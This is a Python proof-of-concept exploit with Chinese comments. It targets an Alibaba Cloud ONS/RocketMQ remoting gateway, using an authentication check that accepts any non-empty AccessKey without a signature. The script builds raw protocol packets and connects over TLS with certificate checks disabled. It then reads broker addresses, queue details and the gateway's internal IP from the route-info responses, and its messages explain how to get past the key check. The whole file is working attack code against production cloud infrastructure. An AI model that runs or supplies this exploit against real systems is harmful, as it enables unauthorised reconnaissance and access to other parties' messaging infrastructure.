# 阿里云 ONS/RocketMQ remoting 网关 name server 路由层未授权读取
# 协议：4B 大端 totalLen(=4+headerLen+bodyLen) | 4B 大端 headerLen | JSON header | body
# code=105 = GET_ROUTEINFO_BY_TOPIC；code=17 = 无该 topic 路由（remark 回显网关内网 IP）
# 鉴权：extFields 里 AccessKey 仅判非空，任意字符串即通过（无需签名/SecretKey）

import socket, ssl, json, struct, sys, argparse

SNI = "mq-internal.aliyuncs.com"
PORT = 8080

def probe(ip, topic, ak, timeout=6.0, opaque=1):
    header = {
        "code": 105,
        "language": "JAVA",
        "version": 1,
        "opaque": opaque,
        "flag": 0,
        "extFields": {"topic": topic},
    }
    if ak is not None:
        header["extFields"]["AccessKey"] = ak
    hb = json.dumps(header, separators=(",", ":")).encode()
    pkt = struct.pack(">II", 4 + len(hb), len(hb)) + hb

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    except Exception:
        pass

    with socket.create_connection((ip, PORT), timeout=timeout) as raw:
        with ctx.wrap_socket(raw, server_hostname=SNI) as s:
            s.sendall(pkt)
            # 读 4B 总长
            head = b""
            while len(head) < 8:
                chunk = s.recv(8 - len(head))
                if not chunk:
                    break
                head += chunk
            if len(head) < 8:
                return None, b""
            total, hlen = struct.unpack(">II", head)
            body = b""
            need = total - 4
            while len(body) < need:
                chunk = s.recv(min(65536, need - len(body)))
                if not chunk:
                    break
                body += chunk
            hjson = body[:hlen]
            bbody = body[hlen:]
            return hjson, bbody


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("ip")
    ap.add_argument("--topic", default="SELF_TEST_TOPIC")
    ap.add_argument("--ak", default="LTAI0000000000FAKE")
    ap.add_argument("--raw", action="store_true", help="也打印 body 原文")
    a = ap.parse_args()

    h, b = probe(a.ip, a.topic, a.ak)
    if h is None:
        print(f"[FAIL] {a.ip}:{PORT} no response (check IP reachability / SNI / TLS)")
        sys.exit(1)
    try:
        j = json.loads(h.decode("utf-8", "replace"))
    except Exception:
        print("[RAW-HEADER]", h[:600])
        sys.exit(2)

    print(f"[*] {a.ip}:{PORT} topic={a.topic} ak={'<none>' if a.ak is None else a.ak}")
    print(f"[*] code={j.get('code')} remark={j.get('remark')}")
    ef = j.get("extFields") or {}
    if ef:
        print(f"[*] extFields={json.dumps(ef, ensure_ascii=False)}")
    if a.raw and b:
        print("[*] body:", b.decode("utf-8", "replace"))

    if j.get("code") == 0 and b:
        try:
            d = json.loads(b.decode())
        except Exception:
            print("[+] raw body (non-json):", b[:800])
            return
        for bd in d.get("brokerDatas", []):
            print(f"[+] brokerName={bd.get('brokerName')} cluster={bd.get('cluster')} "
                  f"addrs={bd.get('brokerAddrs')}")
        for q in d.get("queueDatas", []):
            print(f"[+] queue broker={q.get('brokerName')} "
                  f"read={q.get('readQueueNums')} write={q.get('writeQueueNums')} perm={q.get('perm')}")
    elif j.get("code") == 17:
        print("[i] topic 不存在（code=17），remark 里的 <ip>:8080@<topic>@false 即网关自身内网地址")
    elif j.get("code") == 1:
        print("[i] 缺 AccessKey 字段（__accessKey is blank）→ 加 --ak 任意非空值重发即可进路由层")


if __name__ == "__main__":
    main()
